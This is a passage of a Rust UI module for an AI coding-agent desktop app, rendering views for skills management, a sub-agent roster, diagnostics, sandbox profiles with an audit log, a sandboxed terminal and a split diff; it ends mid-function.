//! Full-Canvas Sonic Harness Views & Production Settings Workbench:
//! - Skills Manager: 2-column master-detail with live `rune_kit::Markdown` preview of `SKILL.md`
//! - Sub-Agent Swarm: summary strip + clean hairlined 15-role roster with thin token bars
//! - Unified Diagnostics: summary bar + `Fix All` CTA + crisp LSP/checker grids + issue list
//! - Per-Session Sandbox: segmented 4-profile selector + capability specs + SHA-256 audit table
//! - Sandbox Terminal (PTY): full dark terminal viewport + docked prompt bar
//! - Worktrees & Split Diff: worktree bar + synced line-numbered side-by-side split diff table
//! - Production Settings Page: 2-column Linear/OpenCode configuration center covering Local LLM
//!   extreme-performance tuning, custom runtime & per-session sandbox controls, project/directory
//!   registry with per-project policies, and Appearance/RTL/Keybindings with TOML persistence

use rune::{
    Align, Color, Cursor, El, FileDialogOptions, Icon, ScrollSpec, Tx, col, edit_access, el, row,
    text, text_input,
};
use sonic_agent::DiffLineKind;
use sonic_sandbox::{PermissionAction, RiskTier, ShellThreatAnalyzer};

use crate::config::{GpuOffloadTier, KvQuantMode, SettingsSection};
use crate::harness::{AgentRoleStatus, SkillOriginFilter};
use crate::inbox::{
    FilesystemAccessPreset, SandboxProfile, ThreadNetworkPolicy, TimelineEntryKind,
};
use crate::soul::SoulScope;
use crate::state::{CenterView, OnboardingTab, SonicLinuxApp};
use crate::theme::{
    Locale, SonicTokens, ThemeMode, Tone, code_block, hairline_h, icon_pill_button, icons, keycap,
    kv_pair, micro_badge, pill_button, progress_meter, project_badge, render_markdown, status_dot,
    surface_card, svg_icon,
};

fn view_header(t: &SonicTokens, title: &str, subtitle: &str, trailing: Option<El>) -> El {
    let mut hdr = row().w_full().justify_between().center_y().gap(16.0).child(
        col()
            .grow(1.0)
            .min_w(0.0)
            .gap(3.0)
            .child(
                text(title.to_owned())
                    .font(t.text_heading())
                    .color(t.text)
                    .truncate(),
            )
            .child(
                text(subtitle.to_owned())
                    .font(t.text_xs())
                    .color(t.text_muted)
                    .wrap(),
            ),
    );
    if let Some(tr) = trailing {
        hdr = hdr.child(tr);
    }
    hdr
}

fn metric_tile(t: &SonicTokens, label: &str, value: String, tone: Tone) -> El {
    col()
        .grow(1.0)
        .min_w(0.0)
        .px(14.0)
        .py(10.0)
        .gap(3.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(
            text(label.to_owned())
                .font(t.text_xs())
                .color(t.text_faint)
                .nowrap(),
        )
        .child(
            text(value)
                .font(t.text_heading())
                .color(t.tone_fg(tone))
                .nowrap(),
        )
}

fn setting_row(t: &SonicTokens, title: &str, desc: &str, control: El, is_last: bool) -> El {
    row()
        .w_full()
        .px(14.0)
        .py(11.0)
        .gap(16.0)
        .justify_between()
        .center_y()
        .border_sides(
            [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
            t.border_subtle,
        )
        .child(
            col()
                .grow(1.0)
                .min_w(0.0)
                .gap(2.0)
                .child(text(title.to_owned()).font(t.text_sm_bold()).color(t.text))
                .child(
                    text(desc.to_owned())
                        .font(t.text_xs())
                        .color(t.text_muted)
                        .wrap(),
                ),
        )
        .child(control)
}

fn toggle_pill<S: 'static>(
    t: &SonicTokens,
    key: &str,
    on: bool,
    on_press: impl Fn(&mut S) + 'static,
) -> El {
    row()
        .key(key)
        .role("button")
        .label(if on { "Enabled" } else { "Disabled" })
        .focusable(true)
        .cursor(Cursor::Pointer)
        .px(10.0)
        .py(5.0)
        .gap(6.0)
        .radius(999.0)
        .fill(if on { t.accent_subtle } else { t.panel })
        .border(
            1.0,
            if on {
                t.accent.alpha(0.6)
            } else {
                t.border_strong
            },
        )
        .hover(t.hover)
        .center_y()
        .on_press(on_press)
        .child(status_dot(
            t,
            if on { Tone::Accent } else { Tone::Neutral },
            6.0,
        ))
        .child(
            text(if on { "Enabled" } else { "Off" })
                .font(t.text_xs_bold())
                .color(if on { t.accent } else { t.text_muted })
                .nowrap(),
        )
}

#[must_use]
pub fn render_skills_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let enabled_cnt = s.harness.skills.iter().filter(|sk| sk.enabled).count();
    let symlink_cnt = s.harness.skills.iter().filter(|sk| sk.is_symlink).count();
    let q_low = s.skills_search_input.text.trim().to_ascii_lowercase();

    let filtered: Vec<(usize, &crate::harness::SkillCard)> = s
        .harness
        .skills
        .iter()
        .enumerate()
        .filter(|(_, sk)| {
            let origin_ok = match s.harness.skill_filter {
                SkillOriginFilter::All => true,
                SkillOriginFilter::AgentsGlobal => sk.origin_badge == "~/.agents",
                SkillOriginFilter::Workspace => !sk.origin_badge.starts_with('~'),
                SkillOriginFilter::Pinned => sk.pinned,
                SkillOriginFilter::Symlinked => sk.is_symlink,
                SkillOriginFilter::Enabled => sk.enabled,
            };
            if !origin_ok {
                return false;
            }
            if q_low.is_empty() {
                return true;
            }
            sk.id.to_ascii_lowercase().contains(&q_low)
                || sk.name.to_ascii_lowercase().contains(&q_low)
                || sk.description.to_ascii_lowercase().contains(&q_low)
                || sk.origin_badge.to_ascii_lowercase().contains(&q_low)
                || sk
                    .repo_source
                    .as_deref()
                    .is_some_and(|r| r.to_ascii_lowercase().contains(&q_low))
        })
        .collect();

    // Filter + search + npx skills native CLI bar
    let mut filter_chips = row().gap(4.0).flex_wrap().center_y();
    for f in SkillOriginFilter::ALL {
        let active = s.harness.skill_filter == f;
        filter_chips = filter_chips.child(pill_button(
            t,
            format!("skills-origin-{}", f.label()),
            f.label(),
            active,
            false,
            move |app: &mut SonicLinuxApp| app.harness.skill_filter = f,
        ));
    }

    let toolbar = col()
        .w_full()
        .padding(12.0)
        .gap(10.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .child(
            row()
                .w_full()
                .gap(8.0)
                .center_y()
                .child(
                    row()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(9.0)
                        .py(6.0)
                        .gap(6.0)
                        .radius(7.0)
                        .fill(t.panel)
                        .border(t.hairline_width, t.border_strong)
                        .center_y()
                        .child(svg_icon(&icons::MAGNIFYING_GLASS, 13.0, t.text_faint))
                        .child(
                            text_input(&s.skills_search_input, t.text_xs())
                                .key("skills-search-input")
                                .label("Filter skills")
                                .grow(1.0)
                                .min_w(0.0)
                                .fill(Color::TRANSPARENT)
                                .color(t.text)
                                .placeholder(
                                    "Filter ~/.agents, symlinks, workspace skills...",
                                    t.text_faint,
                                )
                                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                                    &mut app.skills_search_input
                                })),
                        ),
                )
                .child(
                    row()
                        .grow(1.0)
                        .min_w(0.0)
                        .px(9.0)
                        .py(6.0)
                        .gap(6.0)
                        .radius(7.0)
                        .fill(t.panel)
                        .border(t.hairline_width, t.border_strong)
                        .center_y()
                        .child(svg_icon(&icons::DOWNLOAD, 13.0, t.accent))
                        .child(
                            text_input(&s.npx_skills_input, t.mono_xs())
                                .key("npx-skills-add-input")
                                .label("Install package with npx skills add")
                                .grow(1.0)
                                .min_w(0.0)
                                .fill(Color::TRANSPARENT)
                                .color(t.text)
                                .placeholder("npx skills add owner/repo@skill...", t.text_faint)
                                .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                                    &mut app.npx_skills_input
                                }))
                                .on_submit(|app: &mut SonicLinuxApp, _tx| {
                                    app.run_npx_skills_install();
                                }),
                        ),
                )
                .child(pill_button(
                    t,
                    "npx-skills-install-btn",
                    if s.npx_skills_running {
                        "Installing..."
                    } else {
                        "Install via npx"
                    },
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.run_npx_skills_install(),
                ))
                .child(pill_button(
                    t,
                    "skills-rescan-btn",
                    "Rescan ~/.agents",
                    false,
                    false,
                    |app: &mut SonicLinuxApp| app.rescan_skills(),
                )),
        )
        .child(
            row()
                .w_full()
                .justify_between()
                .center_y()
                .gap(8.0)
                .child(filter_chips)
                .child(
                    row()
                        .gap(5.0)
                        .center_y()
                        .child(pill_button(
                            t,
                            "npx-skills-check-btn",
                            "npx skills check",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| {
                                app.run_npx_skills_args(vec!["check".to_owned()]);
                            },
                        ))
                        .child(pill_button(
                            t,
                            "npx-skills-update-btn",
                            "npx skills update",
                            false,
                            false,
                            |app: &mut SonicLinuxApp| {
                                app.run_npx_skills_args(vec!["update".to_owned(), "-y".to_owned()]);
                            },
                        )),
                ),
        );

    let mut left_list = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    if filtered.is_empty() {
        left_list = left_list.child(
            col().w_full().padding(18.0).gap(4.0).child(
                text("No matching skills found")
                    .font(t.text_xs_bold())
                    .color(t.text_muted),
            ),
        );
    }

    for (pos, &(idx, sk)) in filtered.iter().take(120).enumerate() {
        let selected = idx == s.harness.selected_skill_idx;
        let is_last = pos + 1 == filtered.len().min(120);
        left_list = left_list.child(
            col()
                .key(format!("skill-row-{}", sk.id))
                .role("button")
                .label(sk.name.clone())
                .focusable(true)
                .cursor(Cursor::Pointer)
                .w_full()
                .px(12.0)
                .py(9.0)
                .gap(4.5)
                .fill(if selected {
                    t.surface_active
                } else {
                    Color::TRANSPARENT
                })
                .border_sides(
                    [
                        0.0,
                        0.0,
                        if is_last { 0.0 } else { t.hairline_width },
                        if selected { 2.5 } else { 0.0 },
                    ],
                    if selected { t.accent } else { t.border_subtle },
                )
                .hover(t.hover)
                .on_press(move |app: &mut SonicLinuxApp| app.harness.selected_skill_idx = idx)
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .gap(6.0)
                        .child(
                            row()
                                .gap(6.0)
                                .min_w(0.0)
                                .shrink()
                                .center_y()
                                .child(status_dot(t, sk.trust.tone(), 6.0))
                                .child(
                                    text(format!("/{}", sk.id))
                                        .font(t.mono_xs_bold())
                                        .color(t.text)
                                        .truncate(),
                                )
                                .child(micro_badge(t, sk.origin_badge.clone(), Tone::Neutral)),
                        )
                        .child(pill_button(
                            t,
                            format!("skill-enable-{idx}"),
                            if sk.enabled { "On" } else { "Off" },
                            sk.enabled,
                            false,
                            move |app: &mut SonicLinuxApp| app.harness.toggle_skill(idx),
                        )),
                )
                .child(
                    text(sk.description.clone())
                        .font(t.text_xs())
                        .color(t.text_muted)
                        .truncate(),
                )
                .child(
                    row()
                        .w_full()
                        .justify_between()
                        .center_y()
                        .child(
                            text(if sk.is_symlink {
                                format!("symlink · {}", sk.source)
                            } else {
                                sk.source.clone()
                            })
                            .font(t.mono_xs())
                            .color(t.text_faint)
                            .truncate(),
                        )
                        .child(
                            text(format!("~{} tok", sk.token_estimate))
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .nowrap(),
                        ),
                ),
        );
    }

    let preview = if let Some(sk) = s.harness.skills.get(s.harness.selected_skill_idx) {
        let sel_idx = s.harness.selected_skill_idx;
        let sk_id_use = sk.id.clone();
        let sk_path_open = sk.source_path.clone();
        let mut card = col()
            .w_full()
            .padding(16.0)
            .gap(12.0)
            .radius(10.0)
            .continuous_corners()
            .fill(t.panel_subtle)
            .border(t.hairline_width, t.border_subtle)
            .child(
                row()
                    .w_full()
                    .justify_between()
                    .center_y()
                    .gap(8.0)
                    .pb(10.0)
                    .border_sides([0.0, 0.0, t.hairline_width, 0.0], t.border_subtle)
                    .child(
                        col()
                            .grow(1.0)
                            .min_w(0.0)
                            .gap(2.0)
                            .child(
                                row()
                                    .gap(7.0)
                                    .center_y()
                                    .child(svg_icon(&icons::POST_SKILL, 15.0, t.accent))
                                    .child(
                                        text(format!("/{}  ·  SKILL.md", sk.id))
                                            .font(t.text_body_bold())
                                            .color(t.text)
                                            .truncate(),
                                    ),
                            )
                            .child(
                                text(sk.source_path.display().to_string())
                                    .font(t.mono_xs())
                                    .color(t.text_faint)
                                    .truncate(),
                            ),
                    )
                    .child(
                        row()
                            .gap(5.0)
                            .shrink_by(0.0)
                            .center_y()
                            .child(pill_button(
                                t,
                                "skill-use-in-chat",
                                format!("Use /{}", sk.id),
                                false,
                                true,
                                move |app: &mut SonicLinuxApp| {
                                    app.invoke_skill_in_composer(&sk_id_use);
                                },
                            ))
                            .child(pill_button(
                                t,
                                "skill-pin-toggle",
                                if sk.pinned { "Pinned" } else { "Pin" },
                                sk.pinned,
                                false,
                                move |app: &mut SonicLinuxApp| {
                                    app.harness.toggle_pin_skill(sel_idx);
                                },
                            ))
                            .child(pill_button(
                                t,
                                "skill-mode-toggle",
                                if sk.manual_only {
                                    "Manual / only"
                                } else {
                                    "Smart auto"
                                },
                                !sk.manual_only,
                                false,
                                move |app: &mut SonicLinuxApp| {
                                    app.harness.toggle_manual_only_skill(sel_idx);
                                },
                            )),
                    ),
            )
            .child(
                row()
                    .w_full()
                    .gap(6.0)
                    .flex_wrap()
                    .center_y()
                    .child(micro_badge(t, sk.origin_badge.clone(), Tone::Accent))
                    .child(micro_badge(t, sk.trust.label(), sk.trust.tone()))
                    .child(micro_badge(
                        t,
                        format!("~{} tokens", sk.token_estimate),
                        Tone::Neutral,
                    ))
                    .child(if sk.is_symlink {
                        micro_badge(
                            t,
                            format!(
                                "Symlink -> {}",
                                sk.symlink_target.as_deref().unwrap_or("linked")
                            ),
                            Tone::Info,
                        )
                    } else {
                        rune::el()
                    })
                    .child(if let Some(ref repo) = sk.repo_source {
                        micro_badge(t, format!("npx · {repo}"), Tone::Success)
                    } else {
                        rune::el()
                    })
                    .child(
                        row()
                            .key("skill-open-file")
                            .role("button")
                            .label("Open SKILL.md on disk")
                            .focusable(true)
                            .cursor(Cursor::Pointer)
                            .px(6.0)
                            .py(2.0)
                            .radius(5.0)
                            .hover(t.hover)
                            .on_press(move |_app: &mut SonicLinuxApp, tx: &mut Tx| {
                                let _ = tx.open_path(&sk_path_open);
                            })
                            .child(text("Open file").font(t.mono_xs()).color(t.accent)),
                    ),
            )
            .child(render_markdown(
                t,
                format!("skill-md-{}", sk.id),
                &sk.markdown_preview,
            ));

        if let Some(ref log) = s.npx_skills_log {
            card = card.child(code_block(t, "npx skills output", log));
        }
        card
    } else {
        surface_card(t).child(
            text("Select a skill to inspect its SKILL.md instructions.")
                .font(t.text_sm())
                .color(t.text_muted),
        )
    };

    col()
        .key("view-skills")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(14.0)
        .child(view_header(
            t,
            "Skills Manager",
            "Native ~/.agents symlinks, npx skills CLI, /skill invocation & smart intent auto-recognition",
            Some(
                row()
                    .gap(6.0)
                    .center_y()
                    .child(micro_badge(
                        t,
                        format!("{enabled_cnt}/{} enabled", s.harness.skills.len()),
                        Tone::Accent,
                    ))
                    .child(micro_badge(
                        t,
                        format!("{symlink_cnt} symlinks"),
                        Tone::Info,
                    )),
            ),
        ))
        .child(toolbar)
        .child(
            row()
                .w_full()
                .grow(1.0)
                .min_h(0.0)
                .gap(16.0)
                .child(
                    col()
                        .w(370.0)
                        .h_full()
                        .min_h(0.0)
                        .scroll(ScrollSpec::default())
                        .child(left_list),
                )
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .h_full()
                        .min_h(0.0)
                        .scroll(ScrollSpec::default())
                        .child(preview),
                ),
        )
}

#[must_use]
pub fn render_swarm_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let active_cnt = s
        .harness
        .swarm
        .iter()
        .filter(|r| r.status == AgentRoleStatus::Running)
        .count();
    let done_cnt = s
        .harness
        .swarm
        .iter()
        .filter(|r| r.status == AgentRoleStatus::Completed)
        .count();
    let total_tok: u64 = s.harness.swarm.iter().map(|r| r.tokens_used).sum();

    let stats = row()
        .w_full()
        .gap(10.0)
        .child(metric_tile(
            t,
            "Total roles",
            s.harness.swarm.len().to_string(),
            Tone::Neutral,
        ))
        .child(metric_tile(
            t,
            "Running now",
            active_cnt.to_string(),
            Tone::Accent,
        ))
        .child(metric_tile(
            t,
            "Completed",
            done_cnt.to_string(),
            Tone::Success,
        ))
        .child(metric_tile(
            t,
            "Tokens consumed",
            format!("{:.1}k", total_tok as f64 / 1000.0),
            Tone::Info,
        ));

    let mut table = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    for (idx, role) in s.harness.swarm.iter().enumerate() {
        let is_last = idx + 1 == s.harness.swarm.len();
        table = table.child(
            row()
                .key(format!("swarm-card-{}", role.id))
                .w_full()
                .px(14.0)
                .py(10.0)
                .gap(14.0)
                .center_y()
                .border_sides(
                    [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                    t.border_subtle,
                )
                .hover(t.hover)
                .child(
                    col()
                        .w(200.0)
                        .gap(2.0)
                        .child(
                            row()
                                .gap(7.0)
                                .center_y()
                                .child(status_dot(t, role.status.tone(), 7.0))
                                .child(
                                    text(role.name.clone()).font(t.text_sm_bold()).color(t.text),
                                ),
                        )
                        .child(
                            text(format!("@{} · {}", role.id, role.model))
                                .font(t.mono_xs())
                                .color(t.text_faint)
                                .truncate(),
                        ),
                )
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .gap(2.0)
                        .child(
                            text(role.active_task.clone())
                                .font(t.text_xs_bold())
                                .color(t.text)
                                .truncate(),
                        )
                        .child(
                            text(role.specialty.clone())
                                .font(t.text_xs())
                                .color(t.text_muted)
                                .truncate(),
                        ),
                )
                .child(
                    col()
                        .w(148.0)
                        .gap(3.0)
                        .child(progress_meter(t, role.budget_ratio(), role.status.tone()))
                        .child(
                            text(format!(
                                "{:.1}k / {:.0}k tok",
                                role.tokens_used as f64 / 1000.0,
                                role.token_budget as f64 / 1000.0
                            ))
                            .font(t.mono_xs())
                            .color(t.text_faint),
                        ),
                )
                .child(pill_button(
                    t,
                    format!("swarm-cycle-{idx}"),
                    role.status.label(),
                    role.status == AgentRoleStatus::Running,
                    false,
                    move |app: &mut SonicLinuxApp| app.harness.cycle_agent_status(idx),
                )),
        );
    }

    col()
        .key("view-swarm")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(16.0)
        .scroll(ScrollSpec::default())
        .child(view_header(
            t,
            "Sub-Agent Swarm",
            "15 built-in local specialist roles with isolated token budgets and worktree routing",
            None,
        ))
        .child(stats)
        .child(table)
}

#[must_use]
pub fn render_diagnostics_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let open = s.harness.open_diagnostic_count();
    let ready_lsps = s
        .harness
        .lsp_servers
        .iter()
        .filter(|l| l.status == crate::harness::LspStatus::Ready)
        .count();
    let enabled_checkers = s.harness.checkers.iter().filter(|c| c.enabled).count();

    let stats = row()
        .w_full()
        .gap(10.0)
        .child(metric_tile(
            t,
            "Open issues",
            open.to_string(),
            if open > 0 {
                Tone::Warning
            } else {
                Tone::Success
            },
        ))
        .child(metric_tile(
            t,
            "Active LSPs",
            format!("{ready_lsps}/{}", s.harness.lsp_servers.len()),
            Tone::Accent,
        ))
        .child(metric_tile(
            t,
            "Enabled checkers",
            format!("{enabled_checkers}/{}", s.harness.checkers.len()),
            Tone::Info,
        ));

    let mut diag_table = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle);

    for (idx, d) in s.harness.diagnostics.iter().enumerate() {
        let is_last = idx + 1 == s.harness.diagnostics.len();
        let tone = if d.fixed {
            Tone::Success
        } else {
            d.severity.tone()
        };
        diag_table = diag_table.child(
            row()
                .w_full()
                .px(14.0)
                .py(10.0)
                .gap(12.0)
                .center_y()
                .border_sides(
                    [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                    t.border_subtle,
                )
                .child(micro_badge(
                    t,
                    if d.fixed { "Fixed" } else { d.severity.label() },
                    tone,
                ))
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .gap(2.0)
                        .child(
                            text(d.message.clone())
                                .font(t.text_sm())
                                .color(t.text)
                                .wrap(),
                        )
                        .child(
                            text(format!("{} · {}:{}", d.source, d.file, d.line))
                                .font(t.mono_xs())
                                .color(t.text_faint),
                        ),
                ),
        );
    }

    let mut lsp_chips = row().w_full().gap(6.0).flex_wrap();
    for lsp in &s.harness.lsp_servers {
        lsp_chips = lsp_chips.child(
            row()
                .px(8.0)
                .py(4.0)
                .gap(5.0)
                .radius(6.0)
                .fill(t.panel)
                .border(t.hairline_width, t.border_subtle)
                .center_y()
                .child(status_dot(t, lsp.status.tone(), 5.5))
                .child(text(lsp.name.clone()).font(t.mono_xs()).color(t.text))
                .child(
                    text(lsp.status.label())
                        .font(t.mono_xs())
                        .color(t.text_faint),
                ),
        );
    }

    let mut checker_chips = row().w_full().gap(6.0).flex_wrap();
    for chk in &s.harness.checkers {
        let tone = if chk.issues > 0 {
            Tone::Warning
        } else if chk.enabled {
            Tone::Success
        } else {
            Tone::Neutral
        };
        checker_chips = checker_chips.child(
            row()
                .px(8.0)
                .py(4.0)
                .gap(5.0)
                .radius(6.0)
                .fill(t.panel)
                .border(t.hairline_width, t.border_subtle)
                .center_y()
                .child(status_dot(t, tone, 5.5))
                .child(text(chk.name.clone()).font(t.mono_xs()).color(t.text))
                .child(
                    text(chk.issues.to_string())
                        .font(t.mono_xs_bold())
                        .color(t.tone_fg(tone)),
                ),
        );
    }

    col()
        .key("view-diagnostics")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(16.0)
        .scroll(ScrollSpec::default())
        .child(view_header(
            t,
            "Diagnostics & Checks",
            "Unified live diagnostics across 18 language servers and 32 static checkers",
            Some(icon_pill_button(
                t,
                "diag-fix-all-btn",
                format!("Fix All ({open})"),
                &icons::CHECK,
                false,
                open > 0,
                |app: &mut SonicLinuxApp| {
                    let n = app.harness.fix_all_diagnostics();
                    app.last_notice = Some(format!("Applied {n} safe autofixes"));
                },
            )),
        ))
        .child(stats)
        .child(diag_table)
        .child(
            surface_card(t)
                .child(
                    text(format!(
                        "Language servers ({})",
                        s.harness.lsp_servers.len()
                    ))
                    .font(t.text_sm_bold())
                    .color(t.text),
                )
                .child(lsp_chips),
        )
        .child(
            surface_card(t)
                .child(
                    text(format!("Static checkers ({})", s.harness.checkers.len()))
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(checker_chips),
        )
}

#[must_use]
pub fn render_sandbox_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let caps = s.active_capabilities();
    let valid = s.harness.audit_log.verify_chain();

    let mut presets = row()
        .w_fit()
        .padding(3.0)
        .gap(3.0)
        .radius(9.0)
        .fill(t.panel_subtle)
        .border(t.hairline_width, t.border_subtle)
        .center_y();
    for prof in SandboxProfile::ALL {
        presets = presets.child(pill_button(
            t,
            format!("sandbox-preset-{}", prof.label()),
            prof.label(),
            prof == caps.profile,
            false,
            move |app: &mut SonicLinuxApp| app.set_sandbox_profile(prof),
        ));
    }

    let mut audit_table = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.code_bg)
        .border(t.hairline_width, t.border_subtle);

    let entries: Vec<_> = s.harness.audit_log.entries().iter().rev().collect();
    for (idx, entry) in entries.iter().enumerate() {
        let is_last = idx + 1 == entries.len();
        audit_table = audit_table.child(
            row()
                .w_full()
                .px(12.0)
                .py(8.0)
                .gap(12.0)
                .justify_between()
                .center_y()
                .border_sides(
                    [0.0, 0.0, if is_last { 0.0 } else { t.hairline_width }, 0.0],
                    t.border_subtle,
                )
                .child(
                    col()
                        .grow(1.0)
                        .min_w(0.0)
                        .gap(2.0)
                        .child(
                            text(format!(
                                "#{} [{}] {} → {}",
                                entry.seq, entry.timestamp, entry.action, entry.target
                            ))
                            .font(t.mono_xs_bold())
                            .color(t.text)
                            .truncate(),
                        )
                        .child(
                            text(format!(
                                "prev:{}  sha256:{}",
                                &entry.prev_hash[..12],
                                &entry.hash[..16]
                            ))
                            .font(t.mono_xs())
                            .color(t.text_faint),
                        ),
                )
                .child(micro_badge(
                    t,
                    &entry.decision,
                    if entry.decision.starts_with("DENY") {
                        Tone::Danger
                    } else {
                        Tone::Success
                    },
                )),
        );
    }

    col()
        .key("view-sandbox")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(16.0)
        .scroll(ScrollSpec::default())
        .child(view_header(
            t,
            "Session Sandbox & Audit",
            "OS confinement (AppContainer / bwrap namespaces, seccomp-BPF, cgroups v2) and tamper-evident audit chain",
            Some(micro_badge(
                t,
                if valid {
                    "SHA-256 chain verified"
                } else {
                    "Audit chain broken"
                },
                if valid { Tone::Success } else { Tone::Danger },
            )),
        ))
        .child(presets)
        .child(render_permission_engine_manager_section(
            s,
            t,
            "sandbox-view-perm",
        ))
        .child(
            surface_card(t)
                .child(kv_pair(t, "Namespaces", &caps.namespaces, Tone::Accent))
                .child(kv_pair(t, "Seccomp-BPF", &caps.seccomp, Tone::Success))
                .child(kv_pair(t, "Cgroups v2", &caps.cgroups_v2, Tone::Info))
                .child(kv_pair(t, "Filesystem", &caps.filesystem, Tone::Neutral))
                .child(kv_pair(t, "Network", &caps.network, Tone::Accent))
                .child(code_block(t, "sh", &caps.bwrap_cmd)),
        )
        .child(
            col()
                .w_full()
                .gap(8.0)
                .child(
                    text("Tamper-evident audit log")
                        .font(t.text_sm_bold())
                        .color(t.text),
                )
                .child(audit_table),
        )
}

#[must_use]
pub fn render_terminal_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let mut lines = col()
        .w_full()
        .padding(14.0)
        .gap(4.0)
        .radius(10.0)
        .continuous_corners()
        .fill(t.code_bg)
        .border(t.hairline_width, t.border_subtle);

    for l in &s.harness.terminal_lines {
        lines = lines.child(
            text(l.clone())
                .font(t.mono_sm())
                .color(if l.starts_with('$') { t.accent } else { t.text })
                .selectable(true)
                .wrap(),
        );
    }

    col()
        .key("view-terminal")
        .grow(1.0)
        .min_w(0.0)
        .h_full()
        .min_h(0.0)
        .padding(24.0)
        .gap(14.0)
        .child(view_header(
            t,
            "Sandbox Terminal",
            "Jailed local PTY session routed through sonic-agentd",
            Some(micro_badge(
                t,
                s.active_sandbox_profile().short_badge(),
                s.active_sandbox_profile().tone(),
            )),
        ))
        .child(
            col()
                .w_full()
                .grow(1.0)
                .min_h(0.0)
                .scroll(ScrollSpec::default())
                .child(lines),
        )
        .child(
            row()
                .w_full()
                .px(12.0)
                .py(8.0)
                .gap(10.0)
                .radius(10.0)
                .continuous_corners()
                .fill(t.composer_bg)
                .border(t.hairline_width, t.border_strong)
                .center_y()
                .child(svg_icon(&icons::TERMINAL, 14.0, t.accent))
                .child(
                    text_input(&s.terminal_input, t.mono_sm())
                        .key("full-pty-input")
                        .label("Sandbox PTY command")
                        .grow(1.0)
                        .fill(Color::TRANSPARENT)
                        .color(t.text)
                        .placeholder(
                            "Type shell command (e.g. cargo test -p sonic-desktop)...",
                            t.text_faint,
                        )
                        .on_edit(edit_access(|app: &mut SonicLinuxApp| {
                            &mut app.terminal_input
                        }))
                        .on_submit(|app: &mut SonicLinuxApp, _tx| app.submit_terminal_command()),
                )
                .child(pill_button(
                    t,
                    "full-pty-run",
                    "Run",
                    false,
                    true,
                    |app: &mut SonicLinuxApp| app.submit_terminal_command(),
                )),
        )
}

#[must_use]
pub fn render_worktrees_view(s: &SonicLinuxApp, t: &SonicTokens) -> El {
    let mut wt_pills = row().gap(6.0).flex_wrap();
    for (idx, wt) in s.harness.worktrees.iter().enumerate() {
        wt_pills = wt_pills.child(icon_pill_button(
            t,
            format!("wt-pick-{}", wt.name),
            format!("{} ({})", wt.name, wt.branch),
            &icons::BRANCH,
            idx == s.harness.selected_worktree_idx,
            false,
            move |app: &mut SonicLinuxApp| app.harness.selected_worktree_idx = idx,
        ));
    }

    let active_wt = s.harness.worktrees.get(s.harness.selected_worktree_idx);
    let file_path = active_wt
        .and_then(|w| w.diffs.first())
        .map(|d| d.new_path.as_str())
        .unwrap_or("crates/sonic-desktop/src/theme.rs");
    let rows = active_wt.map(|w| w.split_rows_for(0)).unwrap_or_default();
    let added = rows
        .iter()
        .filter(|r| r.kind == DiffLineKind::Added)
        .count();
    let removed = rows
        .iter()
        .filter(|r| r.kind == DiffLineKind::Removed)
        .count();

    let mut diff_table = col()
        .w_full()
        .radius(10.0)
        .continuous_corners()
        .fill(t.code_bg)
        .border(t.hairline_width, t.border_subtle)
        .child(
            row()
                .w_full()
                .px(12.0)
                .py(8.0)
                .justify_between()
                .center_y()
                .border_sides([0.0, 0.0, t.hairline_width, 0.0], t.border_subtle)
                .child(
                    row()
                        .gap(7.0)
                        .center_y()
                        .child(svg_icon(&icons::SPLIT, 13.0, t.accent))
                        .child(
                            text(file_path.to_owned())
                                .font(t.mono_xs_bold())
                                .color(t.text),
                        ),
                )
                .child(
                    row()
                        .gap(8.0)
                        .center_y()
                        .child(
                            text(format!("+{added}"))
                                .font(t.mono_xs_bold())
                                .color(t.success),
                        )
                        .child(
                            text(format!("-{removed}"))
                                .font(t.mono_xs_bold())
                                .color(t.danger),
                        ),
                ),
        );

    let mut diff_rows = col().w_full().py(4.0);
    for r in rows {
        let left_ln = r
            .old_line_no
            .map(|n| format!("{n:>3}"))
            .unwrap_or_else(|| "   ".to_owned());
        let right_ln = r
            .new_line_no
            .map(|n| format!("{n:>3}"))
            .unwrap_or_else(|| "   ".to_owned());
        let left_txt = r.old_text.unwrap_or_default();
        let right_txt = r.new_text.unwrap_or_default();
        let is_del = !left_txt.is_empty() && r.kind == DiffLineKind::Removed;
        let is_add = !right_txt.is_empty() && r.kind == DiffLineKind::Added;

        diff_rows = diff_rows.child(
            row()
                .w_full()
                .child(
                    row()
                        .grow(1.0)
